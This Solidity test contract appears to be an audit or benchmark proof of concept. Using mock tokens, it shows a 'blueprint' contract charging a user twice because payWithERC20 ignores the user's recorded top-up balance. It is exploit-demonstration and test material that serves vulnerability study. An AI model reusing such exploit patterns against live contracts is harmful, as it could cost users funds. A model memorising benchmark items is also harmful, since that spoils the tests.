// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_212_L09_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    uint256 constant COST = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Owner configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        // Fund user and approve protocol
        mockToken.mint(USER, 300e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), 300e18);

        // Register watched addresses before funds move
        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // User tops up 100e18, expecting credit for future agent creation
        vm.prank(USER);
        blueprint.userTopUp(address(mockToken), COST);
        assertEq(blueprint.userTopUpMp(USER, address(mockToken)), COST, "topup not credited");
        assertEq(mockToken.balanceOf(USER), 200e18, "balance after topup");

        // Directly invoke Payment.payWithERC20: fresh transferFrom, ledger ignored
        address feeWallet = blueprint.feeCollectionWalletAddress();
        vm.prank(USER);
        blueprint.payWithERC20(address(mockToken), COST, USER, feeWallet);

        // Ledger still holds the top-up; user was charged a second time
        assertEq(blueprint.userTopUpMp(USER, address(mockToken)), COST, "ledger should be unchanged");
        assertEq(mockToken.balanceOf(USER), 100e18, "user should have lost 200e18 total");
        assertEq(mockToken.balanceOf(feeWallet), 200e18, "fee wallet should have received 200e18");
    }
}
